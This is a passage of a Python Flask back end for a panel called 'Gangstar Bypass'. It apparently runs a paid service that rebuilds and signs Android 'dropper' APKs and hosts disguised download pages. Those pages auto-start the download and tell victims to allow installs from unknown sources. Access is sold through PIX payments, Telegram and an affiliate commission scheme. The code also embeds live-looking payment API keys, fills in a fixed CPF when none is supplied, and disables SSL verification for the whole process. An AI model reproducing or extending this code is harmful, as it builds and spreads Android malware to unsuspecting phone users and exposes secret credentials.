from flask import Flask, render_template, render_template_string, request, jsonify, send_file, session, redirect, url_for
from urllib.parse import quote
import urllib.request
import urllib.error
import re
import os
import subprocess
import shutil
import xml.etree.ElementTree as ET
from werkzeug.utils import secure_filename
import threading
import json
from datetime import datetime, timedelta
import time
import zipfile
import uuid
import hashlib
import html as html_escape_lib
import ssl

# Desativar verificação estrita de certificados HTTPS globalmente (evita erro de SSL/Certificado auto-assinado no Telegram/API)
try:
    _create_unverified_https_context = ssl._create_unverified_context
except AttributeError:
    pass
else:
    ssl._create_default_https_context = _create_unverified_https_context

# --- CARREGADOR MANUAL DE ARQUIVO .ENV ---
def load_env():
    import os
    env_path = os.path.join(os.path.abspath(os.path.dirname(__file__)), '.env')
    if os.path.exists(env_path):
        with open(env_path, 'r', encoding='utf-8') as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith('#') and '=' in line:
                    key, val = line.split('=', 1)
                    os.environ[key.strip()] = val.strip()

load_env()

BASE_DIR = os.path.abspath(os.path.dirname(__file__))
# Força o Flask a encontrar a pasta templates e static corretamente
app = Flask(__name__, 
            static_folder=os.path.join(BASE_DIR, 'static'),
            template_folder=os.path.join(BASE_DIR, 'templates'))

app.secret_key = 'gangstar_remote_secret_key_2026'
app.config['MAX_CONTENT_LENGTH'] = 2048 * 1024 * 1024
app.config['SESSION_COOKIE_SECURE'] = True  # bypass roda em HTTPS (code.run); cookie Secure p/ iframe cross-site
app.config['SESSION_COOKIE_HTTPONLY'] = True
app.config['SESSION_COOKIE_SAMESITE'] = 'None'  # iframe dentro do CC (cc7771) e cross-site: Lax derruba o POST /upload
app.config['PERMANENT_SESSION_LIFETIME'] = timedelta(days=30)

# Anti brute-force tracker
FAILED_LOGIN_ATTEMPTS = {} # ip -> {"count": int, "blocked_until": datetime}

# 2FA Google Authenticator Tracker
import pyotp
import qrcode
import io
import base64

PENDING_2FA_TOKENS = {} # { two_factor_token: { "username": str, "exp": datetime } }

def generate_totp_secret() -> str:
    """Gera nova chave secreta base32 para Google Authenticator"""
    return pyotp.random_base32()

def generate_totp_qr_and_uri(username: str, secret: str, issuer_name: str = "Gangstar Remote") -> tuple[str, str]:
    """Gera URI e QR Code (Base64 data URL) para o Google Authenticator"""
    totp = pyotp.TOTP(secret)
    uri = totp.provisioning_uri(name=username, issuer_name=issuer_name)
    
    qr = qrcode.QRCode(
        version=1,
        error_correction=qrcode.constants.ERROR_CORRECT_M,
        box_size=8,
        border=2,
    )
    qr.add_data(uri)
    qr.make(fit=True)
    img = qr.make_image(fill_color="black", back_color="white")
    
    buffered = io.BytesIO()
    img.save(buffered, format="PNG")
    img_b64 = base64.b64encode(buffered.getvalue()).decode("utf-8")
    qr_data_url = f"data:image/png;base64,{img_b64}"
    
    return uri, qr_data_url

def verify_totp_code(secret: str, code: str) -> bool:
    """Verifica código de 6 dígitos do Google Authenticator com janela de tolerância de 1 ciclo"""
    if not secret or not code:
        return False
    clean_code = str(code).strip().replace(" ", "").replace("-", "")
    if len(clean_code) != 6 or not clean_code.isdigit():
        return False
    try:
        totp = pyotp.TOTP(secret)
        return bool(totp.verify(clean_code, valid_window=1))
    except Exception:
        return False


@app.after_request
def add_security_headers(response):
    """Aplica cabeçalhos de segurança HTTP."""
    response.headers['X-Frame-Options'] = 'SAMEORIGIN'
    response.headers['X-Content-Type-Options'] = 'nosniff'
    response.headers['X-XSS-Protection'] = '1; mode=block'
    response.headers['Referrer-Policy'] = 'strict-origin-when-cross-origin'
    response.headers['Permissions-Policy'] = 'geolocation=(), microphone=(), camera=()'
    response.headers['Content-Security-Policy'] = "default-src 'self' https: http:; script-src 'self' 'unsafe-inline' 'unsafe-eval' https: http:; style-src 'self' 'unsafe-inline' https: http:; img-src 'self' data: https: http:; font-src 'self' data: https: http:; connect-src 'self' https: http: ws: wss:; frame-ancestors *;"
    return response

# --- CONFIGURAÇÃO DE DOMÍNIO EXCLUSIVO PARA DOWNLOAD DE APK ---
# Se configurado (ex: "http://baixar-app-seguro.com"), o link gerado usará este domínio.
# Se None ou vazio, usará o domínio/IP atual do painel de forma dinâmica (padrão).
APK_DOWNLOAD_DOMAIN = None

import tempfile

# --- VOLUME PERSISTENTE (/app/volume no deploy) ---
# O contêiner é efêmero: morre em todo swap/deploy e outputs/, data.json, uploads/
# e links apagavam — o painel mentia (download 404 de build antigo, histórico que
# sumia). O cc já vive em /app/volume (volume gangstar-data); o gangstar-bypass
# ganha o mesmo (gangstar-bypass-data). Com o volume montado, get_safe_path manda
# TODOS os caminhos de dados pra lá; sem ele (máquina local, sem /app), cai no
# BASE_DIR — comportamento idêntico ao antigo, zero prejuízo.
VOLUME_DIR = os.environ.get("GANGSTAR_VOLUME_DIR", "/app/volume")


def _volume_ready():
    """Só ativa com assinatura de deploy: /app existe E o mount é gravável. Na
    máquina local /app não existe → False → dados no BASE_DIR como antes."""
    if not os.path.isdir("/app"):
        return False
    try:
        os.makedirs(VOLUME_DIR, exist_ok=True)
        test_file = os.path.join(VOLUME_DIR, ".write_test")
        with open(test_file, "w") as f:
            f.write("x")
        os.remove(test_file)
        return True
    except Exception:
        return False


VOL_READY = _volume_ready()

# --- SEED: assets rastreados no git viram semente do volume no primeiro boot ---
# block_screens_logos/, apk_install_logos/, profile_pictures/ e o data.json vivem
# no repo (git). Com o volume esses dirs nasceriam vazios e os assets antigos
# sumiam do painel. Merge nunca-overwrite: o volume é a fonte da verdade, o repo
# é só a semente; roda uma vez (flag .seeded). dropper_rebuild/static/templates
# NÃO entram: o código lê do BASE_DIR (o repo vem no deploy), não do volume.
_SEED_DIRS = ("apk_dropper", "block_screens_logos", "apk_install_logos", "profile_pictures")


def _seed_volume():
    flag = os.path.join(VOLUME_DIR, ".seeded")
    if os.path.exists(flag):
        return
    n = 0
    for d in _SEED_DIRS:
        src = os.path.join(BASE_DIR, d)
        if not os.path.isdir(src):
            continue
        for root, _dirs, files in os.walk(src):
            rel = os.path.relpath(root, src)
            dst_root = os.path.join(VOLUME_DIR, d) if rel == "." else os.path.join(VOLUME_DIR, d, rel)
            os.makedirs(dst_root, exist_ok=True)
            for fn in files:
                target = os.path.join(dst_root, fn)
                if not os.path.exists(target):
                    try:
                        shutil.copy2(os.path.join(root, fn), target)
                        n += 1
                    except Exception:
                        pass
    try:
        with open(flag, "w") as f:
            f.write("1")
        print(f"[volume] {n} asset(s) semeados do repo pro volume ({', '.join(_SEED_DIRS)})")
    except Exception:
        pass


if VOL_READY:
    _seed_volume()


def _sync_role_floor():
    """Floor de roles no boot: o data.json do repo é a semente de roles. Se o
    repo tem role mais forte pra um usuário que o volume (owner > admin >
    operator), o volume sobe; nunca desce. Preserva tudo que o volume tem
    (builds, VIP, config) — só o campo role. Roda todo boot: 29 usuários,
    ~1ms, e auto-cura promoção que o seed one-shot (.seeded) já teria perdido.
    Local (sem volume) não roda — data.json local é soberano."""
    rank = {"operator": 1, "admin": 2, "owner": 3}
    vol_file = os.path.join(VOLUME_DIR, "apk_dropper", "data.json")
    repo_file = os.path.join(BASE_DIR, "apk_dropper", "data.json")
    if not os.path.exists(vol_file) or not os.path.exists(repo_file):
        return
    try:
        with open(repo_file, "r", encoding="utf-8") as f:
            repo_users = json.load(f).get("users", {})
        with open(vol_file, "r", encoding="utf-8") as f:
            vol = json.load(f)
        changed = []
        for uname, u in vol.get("users", {}).items():
            ru = repo_users.get(uname)
            if not ru or not isinstance(u, dict):
                continue
            if rank.get(ru.get("role", ""), 0) > rank.get(u.get("role", ""), 0):
                u["role"] = ru["role"]
                changed.append(uname)
        if changed:
            tmp = vol_file + ".tmp"
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(vol, f, ensure_ascii=False)
            os.replace(tmp, vol_file)
            print(f"[volume] role floor: {', '.join(changed)} promovido(s) pelo repo")
    except Exception as e:
        print(f"[volume] role floor falhou: {e}")


if VOL_READY:
    _sync_role_floor()


def get_safe_path(dirname):
    """Tenta criar o diretório localmente, se falhar usa a pasta temporária do
    sistema. Com volume montado (/app/volume no deploy), os dados vivem lá e
    sobrevivem ao swap de contêiner."""
    root = VOLUME_DIR if VOL_READY else BASE_DIR
    local_path = os.path.join(root, dirname)
    try:
        if not os.path.exists(local_path):
            os.makedirs(local_path, exist_ok=True)
        # Teste de escrita
        test_file = os.path.join(local_path, '.write_test')
        with open(test_file, 'w') as f: f.write('test')
        os.remove(test_file)
        return local_path
    except Exception:
        temp_path = os.path.join(tempfile.gettempdir(), 'gangstar_remote', dirname)
        os.makedirs(temp_path, exist_ok=True)
        print(f"Aviso: Sem permissão em {local_path}. Usando pasta temporária: {temp_path}")
        return temp_path

app.config['UPLOAD_FOLDER'] = get_safe_path('uploads')
app.config['TUTORIALS_FOLDER'] = get_safe_path(os.path.join('uploads', 'tutorials'))
app.config['OUTPUT_FOLDER'] = get_safe_path('outputs')
app.config['APK_LINK_FOLDER'] = get_safe_path('apk_install_links')
app.config['APK_LINK_LOGO_FOLDER'] = get_safe_path('apk_install_logos')
DATA_DIR = get_safe_path('apk_dropper')
DATA_FILE = os.path.join(DATA_DIR, 'data.json')
# Seed: no primeiro boot com volume, o data.json do git (histórico das 504 builds)
# vira a semente do data.json do volume — senão o volume nasceria vazio e todo o
# histórico do painel sumia no primeiro deploy. Depois é cópia única (o volume
# passa a ser a fonte da verdade; o do git fica como semente).
if VOL_READY and not os.path.exists(DATA_FILE):
    _seed_file = os.path.join(BASE_DIR, 'apk_dropper', 'data.json')
    if os.path.exists(_seed_file):
        try:
            with open(_seed_file, 'rb') as _sf, open(DATA_FILE, 'wb') as _df:
                _df.write(_sf.read())
            print(f"[volume] data.json semeado do git pro volume ({_seed_file})")
        except Exception as _seed_err:
            print(f"[volume] falha ao semear data.json: {_seed_err}")

DROPPER_TEMPLATE = os.path.join(BASE_DIR, "dropper_rebuild")
SIGNER_JAR = os.path.join(BASE_DIR, "signer.jar")
APKTOOL_JAR = os.path.join(BASE_DIR, "apktool.jar")

SEED = 276813
BUILD_STATUS = {}

def set_build_status(build_id, info):
    """Atualiza o status em memória E persiste em uploads/.build_status/<id>.json.
    Sem isso, um restart da instância (503 'no healthy upstream') zerava o
    BUILD_STATUS e o /status voltava 'Desconhecido' pra sempre, com o polling
    rodando em loop. O arquivo sobrevive ao restart."""
    BUILD_STATUS[build_id] = info
    try:
        d = os.path.join(app.config['UPLOAD_FOLDER'], '.build_status')
        os.makedirs(d, exist_ok=True)
        with open(os.path.join(d, build_id + '.json'), 'w', encoding='utf-8') as f:
            json.dump(info, f, ensure_ascii=False)
    except Exception as e:
        print(f"[build_status] persist falhou {build_id}: {e}")

def get_build_status(build_id):
    if build_id in BUILD_STATUS:
        return BUILD_STATUS[build_id]
    try:
        with open(os.path.join(app.config['UPLOAD_FOLDER'], '.build_status', build_id + '.json'), encoding='utf-8') as f:
            info = json.load(f)
        BUILD_STATUS[build_id] = info
        return info
    except Exception:
        return {"status": "Desconhecido", "progress": 0}

def _sweep_stale_builds():
    """Na subida, qualquer build persistido com progress < 100 e sem erro e'
    orfao de um restart (a thread daemon morre com a instancia) — marca como
    erro para o polling parar em vez de ficar em 80% para sempre."""
    try:
        d = os.path.join(app.config['UPLOAD_FOLDER'], '.build_status')
        if not os.path.isdir(d):
            return
        for name in os.listdir(d):
            if not name.endswith('.json'):
                continue
            path = os.path.join(d, name)
            try:
                with open(path, encoding='utf-8') as f:
                    info = json.load(f)
                if info.get('progress', 0) < 100 and not info.get('error'):
                    info = {"status": "Instância reiniciou durante o build — inicie novamente", "progress": 0, "error": True}
                    with open(path, 'w', encoding='utf-8') as f:
                        json.dump(info, f, ensure_ascii=False)
                    BUILD_STATUS[name[:-5]] = info
            except Exception:
                pass
    except Exception as e:
        print(f"[sweep] {e}")

# --- TOOLCHAIN RESOLUTION (java/keytool/apksigner sem depender do PATH) ---
# A esteira chama `java -jar apktool.jar` pelado. Em máquinas onde o JDK não está
# no PATH (ex: Windows com JDKs só em ~/.jdks — e o INICIAR_PROJETO.bat não arruma
# isso), o build morria no step do apktool com "'java' não é reconhecido".
# Ordem: PATH → JAVA_HOME → ~/.jdks/*/bin → dirs comuns → SDK (apksigner). Quem
# já tem no PATH não muda nada (which() vence) — zero prejuízo.
def _resolve_tool(name):
    import shutil
    import glob as _glob
    found = shutil.which(name)
    if found:
        return found
    nt = os.name == "nt"
    home = os.path.expanduser("~")
    ex = ".exe" if nt else ""
    globs = []
    jh = os.environ.get("JAVA_HOME")
    if jh:
        globs.append(os.path.join(jh, "bin", "java" + ex if name == "java" else name + ex))
    for base in (os.path.join(home, ".jdks"), r"C:\Program Files\Java",
                 r"C:\Program Files\Eclipse Adoptium", r"C:\Program Files\Microsoft",
                 r"C:\Program Files\Android\Android Studio\jbr"):
        suffix = "java" if name == "java" else name
        globs.append(os.path.join(base, "*", "bin", suffix + ex))
        globs.append(os.path.join(base, "bin", suffix + ex))
    if name == "apksigner":
        for env in ("ANDROID_HOME", "ANDROID_SDK_ROOT"):
            if os.environ.get(env):
                globs.append(os.path.join(os.environ[env], "build-tools", "*", name + (".bat" if nt else "")))
        for base in (os.path.join(home, "tools", "android-sdk"),
                     os.path.join(home, "AppData", "Local", "Android", "Sdk")):
            globs.append(os.path.join(base, "build-tools", "*", name + (".bat" if nt else "")))
    for g in globs:
        for c in _glob.glob(g):
            return c
    return name

JAVA_BIN = _resolve_tool("java")
KEYTOOL_BIN = _resolve_tool("keytool")
APKSIGNER_BIN = _resolve_tool("apksigner")

def get_short_path_name(long_name):
    if not long_name or os.name != 'nt':
        return long_name
    try:
        import ctypes
        from ctypes import wintypes
        GetShortPathNameW = ctypes.windll.kernel32.GetShortPathNameW
        GetShortPathNameW.argtypes = [wintypes.LPCWSTR, wintypes.LPWSTR, wintypes.DWORD]
        GetShortPathNameW.restype = wintypes.DWORD
        
        buf_size = GetShortPathNameW(long_name, None, 0)
        if buf_size == 0:
            return long_name
        buf = ctypes.create_unicode_buffer(buf_size)
        GetShortPathNameW(long_name, buf, buf_size)
        return buf.value
    except:
        return long_name


SITE_SETTINGS_DEFAULTS = {
    "site_color": "#00bfff",
    "site_language": "pt-BR",
    "compact_mode": False
}

SITE_LANGUAGES = {"pt-BR", "en-US", "es-ES", "fr-FR"}

SITE_COLOR_PRESETS = {
    "#00bfff", "#8cc856", "#ff3b7f", "#a855f7", "#f59e0b", "#22c55e", "#ef4444"
}


# --- PROGRAMA DE INDICAÇÕES / COMISSÕES ---
AFFILIATE_DEFAULT_COMMISSION_PERCENT = 30.0
AFFILIATE_STATUSES = {"pending", "approved", "paid", "cancelled"}
AFFILIATE_STATUS_LABELS = {
    "pending": "Pendente",
    "approved": "Aprovada",
    "paid": "Paga",
    "cancelled": "Cancelada"
}


def _safe_float(value, default=0.0, minimum=None, maximum=None):
    """Converte valores numéricos vindos do JSON de forma segura."""
    try:
        number = float(str(value).replace(',', '.'))
    except Exception:
        number = default
    if minimum is not None and number < minimum:
        number = minimum
    if maximum is not None and number > maximum:
        number = maximum
    return number


def _affiliate_safe_text(value, max_len=160):
    """Normaliza texto curto para evitar campos gigantes no banco JSON de afiliados."""
    text = str(value or '').strip()
    if len(text) > max_len:
        text = text[:max_len]
    return text


def generate_referral_code(username, used_codes=None):
    """Gera um código de indicação simples, legível e único por usuário."""
    used_codes = used_codes or set()
    base = ''.join(ch for ch in str(username).upper() if ch.isalnum())[:10] or 'OPERADOR'
    candidate = base
    counter = 2
    while candidate in used_codes:
        suffix = str(counter)
        candidate = f"{base[:max(1, 12 - len(suffix))]}{suffix}"
        counter += 1
    return candidate


def build_referral_link(referral_code):
    """Monta um link copiável para o operador divulgar."""
    try:
        return f"{request.host_url.rstrip('/')}/painel?ref={referral_code}"
    except Exception:
        return f"/painel?ref={referral_code}"



# --- PEDIDOS PÚBLICOS DE ACESSO COM INDICAÇÃO ---
ACCESS_ORDER_STATUSES = {"pending", "telegram_contacted", "approved", "cancelled"}
ACCESS_ORDER_STATUS_LABELS = {
    "pending": "Pendente",
    "telegram_contacted": "Telegram acionado",
    "approved": "Aprovada",
    "cancelled": "Cancelada"
}
TELEGRAM_ACCESS_USERNAME = "risadinhaxx7"
TELEGRAM_ACCESS_URL = f"https://t.me/{TELEGRAM_ACCESS_USERNAME}"

# --- CONFIGURAÇÃO DAS APIS DE PAGAMENTO PIX ---
PIXGATE_API_KEY = os.environ.get('PIXGATE_API_KEY', 'pixgate_live_b4xOoRSg49tFTBi3P9YRGV2nCFBjiUCh')
PIXGATE_API_URL = "https://app.pixgateip.com"

NEXUSPAG_API_KEY = os.environ.get('NEXUSPAG_API_KEY', 'nxp_live_3628c46631a91cc627f9e68d23b9a66d7fdc04f4662581f8c5fffdf0745cc5d8')
NEXUSPAG_API_URL = "https://api.nexuspag.com"

OWNER_PIX_KEY = os.environ.get('OWNER_PIX_KEY', 'suachavepix@email.com')

def generate_static_pix_payload(pix_key, amount, description):
    """
    Gera a linha digitável (payload) de um PIX estático padrão EMV.
    """
    def crc16(data: str) -> str:
        crc = 0xFFFF
        for char in data:
            crc ^= ord(char) << 8
            for _ in range(8):
                if crc & 0x8000:
                    crc = (crc << 1) ^ 0x1021
                else:
                    crc = crc << 1
                crc &= 0xFFFF
        return f"{crc:04X}"

    parts = {'00': '01'}
    merchant_info_parts = {'00': 'br.gov.bcb.pix', '01': pix_key}
    if description:
        merchant_info_parts['02'] = description[:25]
    merchant_info_str = ''.join(f"{k}{len(v):02d}{v}" for k, v in sorted(merchant_info_parts.items()))
    parts['26'] = merchant_info_str
    parts['52'] = '0000'
    parts['53'] = '986'
    if amount > 0:
        parts['54'] = f"{amount:.2f}"
    parts['58'] = 'BR'
    
    import unicodedata
    clean_name = ''.join(c for c in unicodedata.normalize('NFD', 'GANGSTAR BYPASS') if unicodedata.category(c) != 'Mn')
    clean_name = ''.join(c for c in clean_name if c.isalnum() or c == ' ')[:25].strip()
    parts['59'] = clean_name or 'GANGSTAR BYPASS'
    
    clean_city = ''.join(c for c in unicodedata.normalize('NFD', 'SAO PAULO') if unicodedata.category(c) != 'Mn')
    clean_city = ''.join(c for c in clean_city if c.isalnum() or c == ' ')[:15].strip()
    parts['60'] = clean_city or 'SAO PAULO'
    
    parts['62'] = '0503***'
    
    payload = ''.join(f"{k}{len(v):02d}{v}" for k, v in sorted(parts.items()))
    payload += '6304'
    payload += crc16(payload)
    return payload

def create_pix_charge(amount, cpf, name, description, postback_url):
    """
    Gera uma cobrança PIX via API oficial NexusPag (https://api.nexuspag.com/api/pix/create).
    """
    import json
    import urllib.request
    import uuid
    
    clean_cpf = ''.join(filter(str.isdigit, str(cpf or '')))
    if not clean_cpf or len(clean_cpf) not in (11, 14):
        clean_cpf = "89531639949"

    clean_name = ''.join(c for c in (name or "Cliente Bypass") if c.isalnum() or c == ' ').strip()[:50] or "Cliente Bypass"

    # 1. TENTATIVA VIA NEXUSPAG OFFICIAL API (/api/pix/create)
    if NEXUSPAG_API_KEY:
        nexus_endpoints = [
            "https://api.nexuspag.com/api/pix/create",
            "https://nexuspag.com/api/pix/create"
        ]
        nexus_headers = {
            "Content-Type": "application/json",
            "x-api-key": NEXUSPAG_API_KEY,
            "User-Agent": "Mozilla/5.0"
        }
        charge_amount = int(min(float(amount), 1000.00))
        nexus_payload = {
            "amount": charge_amount,
            "description": (description or "Acesso Bypass")[:50],
            "customer": {
                "name": clean_name,
                "email": f"{clean_name.lower().replace(' ', '')}@email.com",
                "cpf": clean_cpf
            }
        }
        if postback_url and str(postback_url).startswith("https://") and "127.0.0.1" not in str(postback_url) and "localhost" not in str(postback_url):
            nexus_payload["webhook_url"] = postback_url

        for endpoint in nexus_endpoints:
            try:
                req = urllib.request.Request(
                    endpoint,
                    data=json.dumps(nexus_payload).encode('utf-8'),
                    headers=nexus_headers,
                    method='POST'
                )
                with urllib.request.urlopen(req, timeout=8) as response:
                    res_data = json.loads(response.read().decode('utf-8'))
                    if res_data and res_data.get('success'):
                        tx = res_data.get('transaction', {})
                        pix_code = tx.get('pix_copia_cola') or tx.get('qr_code') or tx.get('pix_code') or tx.get('pix')
                        trans_id = tx.get('id') or tx.get('txid')
                        qr_base64 = tx.get('qr_code_base64')
                        if pix_code:
                            print(f"[NexusPag API] Cobrança PIX de R$ {charge_amount} gerada com sucesso via {endpoint}! TXID: {trans_id}")
                            return {
                                "id": trans_id or f"nxp_{uuid.uuid4().hex[:12]}",
                                "pix": pix_code,
                                "qr_code_base64": qr_base64,
                                "gateway": "nexuspag",
                                "raw": res_data
                            }
            except Exception as e:
                print(f"[NexusPag API Error] {endpoint}: {e}")

    # 2. TENTATIVA VIA PIXGATE API
    if PIXGATE_API_KEY:
        try:
            url = f"{PIXGATE_API_URL.rstrip('/')}/api/v1/cashin"
            headers = {
                "Content-Type": "application/json",
                "Apikey": PIXGATE_API_KEY,
                "User-Agent": "Mozilla/5.0"
            }
            payload = {
                "nome": clean_name,
                "valor": float(amount),
                "cpf": clean_cpf,
                "descricao": description[:50],
            }
            if postback_url:
                payload["postback"] = postback_url

            req = urllib.request.Request(
                url,
                data=json.dumps(payload).encode('utf-8'),
                headers=headers,
                method='POST'
            )
            with urllib.request.urlopen(req, timeout=6) as response:
                res_data = json.loads(response.read().decode('utf-8'))
                if res_data and 'pix' in res_data:
                    res_data['gateway'] = 'pixgate'
                    return res_data
        except Exception as e:
            print(f"Erro ao criar cobranca Pixgate: {e}")

    return None



def normalize_referral_code(value):
    """Normaliza um código de indicação informado publicamente."""
    code = str(value or '').strip().upper()
    return ''.join(ch for ch in code if ch.isalnum() or ch in ('-', '_'))[:40]


def find_referrer_by_code(data, referral_code):
    """Retorna (username, user_data) do indicador pelo código, se existir e estiver habilitado."""
    code = normalize_referral_code(referral_code)
    if not code:
        return None, None
    for username, user_data in data.get('users', {}).items():
        if not isinstance(user_data, dict):
            continue
        saved_code = normalize_referral_code(user_data.get('referral_code'))
        if saved_code == code and user_data.get('affiliate_enabled', True):
            return username, user_data
    return None, None


def generate_access_order_id(data):
    """Gera um identificador legível e único para a ordem de acesso."""
    used = {str(order.get('id', '')) for order in data.get('access_orders', []) if isinstance(order, dict)}
    prefix = datetime.now().strftime('ORD-%Y%m%d-%H%M%S')
    for _ in range(20):
        candidate = f"{prefix}-{uuid.uuid4().hex[:6].upper()}"
        if candidate not in used:
            return candidate
    return f"ORD-{uuid.uuid4().hex.upper()}"


def build_telegram_access_message(order, referrer_username=None):
    """Cria a mensagem padrão para solicitar liberação/criação de login no Telegram."""
    referrer = referrer_username or order.get('referrer_username') or 'não localizado'
    created_at = order.get('created_at') or datetime.now().isoformat()
    try:
        created_display = datetime.fromisoformat(created_at).strftime('%d/%m/%Y %H:%M')
    except Exception:
        created_display = created_at
    lines = [
        "Solicitação de criação/liberação de login",
        f"Ordem: {order.get('id')}",
        f"Usuário solicitado: {order.get('requested_username')}",
        f"Contato do cliente: {order.get('customer_contact') or 'não informado'}",
        f"Código do indicador: {order.get('referral_code')}",
        f"Indicador localizado: {referrer}",
        f"Status: {ACCESS_ORDER_STATUS_LABELS.get(order.get('status'), order.get('status', 'pendente'))}",
        f"Criado em: {created_display}",
        "Observação: o desconto depende de aprovação administrativa antes da liberação do acesso."
    ]
    return "\n".join(lines)


def build_telegram_share_url(message):
    """Monta URL web para abrir o perfil diretamente com o texto pré-preenchido."""
    return f"https://t.me/{TELEGRAM_ACCESS_USERNAME}?text={quote(message, safe='')}"


def build_telegram_deep_link(message):
    """Monta link profundo para abrir o perfil diretamente no aplicativo com o texto pré-preenchido."""
    return f"tg://resolve?domain={TELEGRAM_ACCESS_USERNAME}&text={quote(message, safe='')}"


def notify_telegram_access_order(order, data):
    """
    Tenta notificar via Bot API quando TELEGRAM_BOT_TOKEN e TELEGRAM_CHAT_ID existem.
    Sem essas variáveis, retorna link de Telegram com mensagem pronta para envio manual.
    """
    message = build_telegram_access_message(order, order.get('referrer_username'))
    share_url = build_telegram_share_url(message)
    deep_link = build_telegram_deep_link(message)
    bot_token = get_telegram_bot_token()
    chat_id = get_telegram_chat_id()
    result = {
        "telegram_username": TELEGRAM_ACCESS_USERNAME,
        "telegram_url": TELEGRAM_ACCESS_URL,
        "telegram_share_url": share_url,
        "telegram_deep_link": deep_link,
        "telegram_message": message,
        "telegram_sent": False,
        "telegram_error": None,
        "telegram_mode": "manual_link"
    }
    if not bot_token or not chat_id:
        return result
    try:
        payload = json.dumps({"chat_id": chat_id, "text": message}).encode('utf-8')
        req = urllib.request.Request(
            f"https://api.telegram.org/bot{bot_token}/sendMessage",
            data=payload,
            headers={"Content-Type": "application/json"},
            method="POST"
        )
        with urllib.request.urlopen(req, timeout=8) as response:
            body = response.read().decode('utf-8', errors='ignore')
        result.update({
            "telegram_sent": True,
            "telegram_mode": "bot_api",
            "telegram_response": body[:1000]
        })
    except Exception as exc:
        result.update({
            "telegram_error": str(exc)[:300],
            "telegram_mode": "manual_link_fallback"
        })
    return result


def normalize_access_order_record(record, users):
    """Garante campos obrigatórios das ordens públicas de acesso."""
    if not isinstance(record, dict):
        return None, True
    modified = False
    if not record.get('id'):
        record['id'] = f"ORD-{uuid.uuid4().hex.upper()}"
        modified = True
    for key, max_len in (
        ('requested_username', 80), ('customer_contact', 160), ('referral_code', 40),
        ('referrer_username', 80), ('status', 30), ('notes', 600), ('telegram_url', 300),
        ('telegram_share_url', 1200), ('telegram_deep_link', 1200), ('telegram_message', 1500), ('telegram_error', 300)
    ):
        cleaned = _affiliate_safe_text(record.get(key), max_len)
        if key == 'referral_code':
            cleaned = normalize_referral_code(cleaned)
        if key == 'status' and cleaned not in ACCESS_ORDER_STATUSES:
            cleaned = 'pending'
        if record.get(key, '') != cleaned:
            record[key] = cleaned
            modified = True
    if 'password' not in record:
        record['password'] = ''
        modified = True
    if 'telegram_sent' not in record:
        record['telegram_sent'] = False
        modified = True
    if 'created_at' not in record or not record.get('created_at'):
        record['created_at'] = datetime.now().isoformat()
        modified = True
    if 'updated_at' not in record:
        record['updated_at'] = record.get('created_at')
        modified = True
    if 'approved_at' not in record:
        record['approved_at'] = None
        modified = True
    if 'cancelled_at' not in record:
        record['cancelled_at'] = None
        modified = True
    if record.get('referrer_username') and record.get('referrer_username') not in users:
        found_user, _ = find_referrer_by_code({"users": users}, record.get('referral_code'))
        if found_user:
            record['referrer_username'] = found_user
            modified = True
    return record, modified


def serialize_access_order(order, include_secret=False):
    """Retorna uma ordem pronta para API, omitindo senha salvo quando explicitamente solicitado."""
    item = dict(order)
    item['status_label'] = ACCESS_ORDER_STATUS_LABELS.get(item.get('status'), item.get('status', ''))
    if not include_secret:
        item.pop('password', None)
    return item

# --- LINKS DE INSTALAÇÃO / DOWNLOAD APK ---
APK_LINK_HTML_MAX_LEN = 20000
APK_LINK_ALLOWED_LOGO_EXTS = {'.png', '.jpg', '.jpeg', '.webp', '.gif'}


def _apk_link_safe_text(value, max_len=160):
    """Normaliza texto curto usado em metadados dos links APK."""
    text = str(value or '').strip()
    if len(text) > max_len:
        text = text[:max_len]
    return text


def _apk_link_safe_multiline(value, max_len=APK_LINK_HTML_MAX_LEN):
    """Normaliza textos maiores, como HTML customizado da página pública."""
    text = str(value or '').replace('\x00', '').strip()
    if len(text) > max_len:
        text = text[:max_len]
    return text


def _apk_link_safe_color(value, default='#00bfff'):
    color = str(value or '').strip().lower()
    if not color.startswith('#'):
        color = '#' + color
    if len(color) == 7 and color.count('#') == 1 and all(ch in '0123456789abcdef#' for ch in color):
        return color
    return default


def generate_apk_public_slug(data):
    """Gera um slug aleatório, limpo e sem relação com IP, arquivo ou usuário."""
    used = {str(item.get('slug') or item.get('token') or '') for item in data.get('apk_links', [])}
    for _ in range(30):
        candidate = (uuid.uuid4().hex[:12] + uuid.uuid4().hex[:4]).lower()
        if candidate not in used:
            return candidate
    return uuid.uuid4().hex


def get_apk_public_slug(record):
    return _apk_link_safe_text(record.get('slug') or record.get('token') or record.get('id'), 80)


def build_apk_clean_path(token):
    """Retorna o caminho copiável sem host/IP."""
    return f"/meuspp/{token}"


def build_apk_install_link(token):
    """Monta URL absoluta quando houver host, mantendo compatibilidade com abertura no painel."""
    clean_path = build_apk_clean_path(token)
    if APK_DOWNLOAD_DOMAIN:
        url = f"{APK_DOWNLOAD_DOMAIN.rstrip('/')}{clean_path}"
    else:
        try:
            url = f"{request.host_url.rstrip('/')}{clean_path}"
        except Exception:
            url = clean_path

    try:
        import urllib.parse
        parsed = urllib.parse.urlparse(url)
        if parsed.hostname in ('localhost', '127.0.0.1'):
            parsed = parsed._replace(netloc='meusapp')
            url = urllib.parse.urlunparse(parsed)
    except Exception:
        pass
    return url


def get_apk_logo_url(link, public_slug):
    filename = secure_filename(link.get('logo_filename') or '')
    if not filename:
        return ''
    logo_path = os.path.join(app.config.get('APK_LINK_LOGO_FOLDER', ''), filename)
    if not os.path.exists(logo_path):
        return ''
    return f"/meuspp/{public_slug}/logo"


def render_apk_download_page(link, public_slug, ref=None):
    """Renderiza a página pública de download com HTML customizado opcional."""
    app_name_raw = link.get('app_name') or 'Aplicativo'
    title_raw = link.get('landing_title') or f'Instalar {app_name_raw}'
    description_raw = link.get('landing_description') or 'O download do APK será iniciado automaticamente. No Android, confirme a instalação quando o sistema solicitar e autorize a fonte do navegador se necessário.'
    button_raw = link.get('button_text') or 'Baixar e instalar APK'
    accent_color = _apk_link_safe_color(link.get('accent_color'), '#00bfff')
    download_url = f"/meuspp/{html_escape_lib.escape(public_slug)}/download"
    if ref:
        download_url += f"?ref={html_escape_lib.escape(ref)}"
    logo_url = get_apk_logo_url(link, public_slug)

    app_name = html_escape_lib.escape(app_name_raw)
    title = html_escape_lib.escape(title_raw)
    description = html_escape_lib.escape(description_raw)
    button_text = html_escape_lib.escape(button_raw)
    logo_html = (
